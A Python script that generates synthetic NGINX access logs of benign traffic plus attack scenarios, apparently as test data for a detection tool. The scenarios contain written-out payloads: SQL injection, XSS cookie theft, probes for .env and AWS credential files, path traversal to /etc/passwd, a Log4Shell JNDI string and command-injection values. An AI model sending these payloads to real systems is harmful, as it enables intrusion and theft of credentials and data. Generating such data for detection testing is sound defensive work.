"""Generate realistic NGINX access logs: benign traffic + attack scenarios.

Uses RFC 5737 documentation IP ranges so nothing points at real hosts.
Deterministic (seeded) so tests and demos are reproducible.
"""

from __future__ import annotations

import random
from datetime import datetime, timedelta, timezone
from urllib.parse import quote

BROWSERS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
]
PAGES = ["/", "/products", "/products/42", "/cart", "/search?q=shoes", "/about", "/static/app.js",
         "/static/style.css", "/api/v1/items?page=2", "/rest/products/search?q=apple"]


class LogWriter:
    def __init__(self, start: datetime):
        self.lines: list[tuple[datetime, str]] = []
        self.start = start

    def add(self, ts, ip, method, uri, status, size, ua, ref="-"):
        stamp = ts.strftime("%d/%b/%Y:%H:%M:%S %z")
        self.lines.append((ts, f'{ip} - - [{stamp}] "{method} {uri} HTTP/1.1" {status} {size} "{ref}" "{ua}"'))

    def render(self) -> str:
        return "\n".join(line for _, line in sorted(self.lines, key=lambda x: x[0])) + "\n"


def generate(seed: int = 7, start: datetime | None = None) -> str:
    rng = random.Random(seed)
    start = start or datetime(2026, 12, 1, 14, 0, 0, tzinfo=timezone.utc)
    w = LogWriter(start)

    # --- benign users --------------------------------------------------------
    for _ in range(400):
        ip = f"198.51.100.{rng.randint(10, 60)}"
        ts = start + timedelta(seconds=rng.randint(0, 3600))
        page = rng.choice(PAGES)
        w.add(ts, ip, "GET", page, 200, rng.randint(400, 9000), rng.choice(BROWSERS))
    for _ in range(15):  # a few normal failed logins / typos
        ts = start + timedelta(seconds=rng.randint(0, 3600))
        w.add(ts, f"198.51.100.{rng.randint(10, 60)}", "POST", "/rest/user/login", 401, 120, BROWSERS[0])
    for _ in range(10):
        ts = start + timedelta(seconds=rng.randint(0, 3600))
        w.add(ts, f"198.51.100.{rng.randint(10, 60)}", "GET", "/favicon.ico", 404, 0, BROWSERS[1])

    # --- Scenario 1: SQL injection campaign that partially succeeds --------
    ip, t = "203.0.113.10", start + timedelta(minutes=5)
    sqli = ["' OR 1=1--", "1' UNION SELECT username,password FROM users--",
            "1 AND SLEEP(5)", "' AND '1'='1", "1; DROP TABLE users--"]
    for n, p in enumerate(sqli * 3):
        status, size = (200, 18234) if n == 6 else (403, 250)
        w.add(t + timedelta(seconds=n * 3), ip, "GET", f"/rest/products/search?q={quote(p)}", status, size,
              "sqlmap/1.8.2#stable (https://sqlmap.org)")

    # --- Scenario 2: XSS probing ---------------------------------------------
    ip, t = "203.0.113.25", start + timedelta(minutes=12)
    for n, p in enumerate(["<script>alert(1)</script>", "<img src=x onerror=alert(document.cookie)>",
                           "javascript:alert(1)", "<svg/onload=alert(1)>"]):
        w.add(t + timedelta(seconds=n * 7), ip, "GET", f"/search?q={quote(quote(p))}", 403, 250, BROWSERS[2])

    # --- Scenario 3: scanner / forced browsing --------------------------------
    ip, t = "192.0.2.77", start + timedelta(minutes=20)
    probes = ["/.env", "/.git/config", "/wp-admin/", "/phpmyadmin/", "/server-status", "/backup.zip",
              "/admin", "/config.php", "/old/", "/test/", "/dev/", "/api/v0/", "/console", "/actuator/env",
              "/.aws/credentials", "/debug", "/cgi-bin/test.cgi", "/login.jsp", "/manager/html", "/install.php",
              "/web.config", "/backup.sql", "/staging/", "/db/", "/private/"]
    for n, p in enumerate(probes):
        w.add(t + timedelta(seconds=n * 2), ip, "GET", p, 404, 150, "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None)")
    for n, p in enumerate(["/../../../../etc/passwd", "/static/..%2f..%2f..%2fetc%2fpasswd"]):
        w.add(t + timedelta(seconds=60 + n), ip, "GET", p, 400, 150, "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None)")

    # --- Scenario 4: credential brute force -----------------------------------
    ip, t = "203.0.113.50", start + timedelta(minutes=30)
    for n in range(40):
        w.add(t + timedelta(seconds=n), ip, "POST", "/rest/user/login", 401, 120, "python-requests/2.32.3")

    # --- Scenario 5: Log4Shell + command injection, backend errors ------------
    ip, t = "192.0.2.200", start + timedelta(minutes=41)
    w.add(t, ip, "GET", "/api/v1/items", 200, 512, "${jndi:ldap://192.0.2.200:1389/a}")
    w.add(t + timedelta(seconds=4), ip, "GET", f"/api/v1/ping?host={quote('127.0.0.1; cat /etc/passwd')}",
          500, 3100, "curl/8.5.0")
    w.add(t + timedelta(seconds=9), ip, "GET", f"/api/v1/ping?host={quote('127.0.0.1 | whoami')}",
          500, 2900, "curl/8.5.0")

    # --- Scenario 6: internal vuln scan (allowlisted - must NOT be blocked) ---
    ip, t = "10.20.0.5", start + timedelta(minutes=50)
    for n, p in enumerate(["/.env", "/.git/config", "/server-status"]):
        w.add(t + timedelta(seconds=n), ip, "GET", p, 404, 150, "Nessus SOAP")

    return w.render()
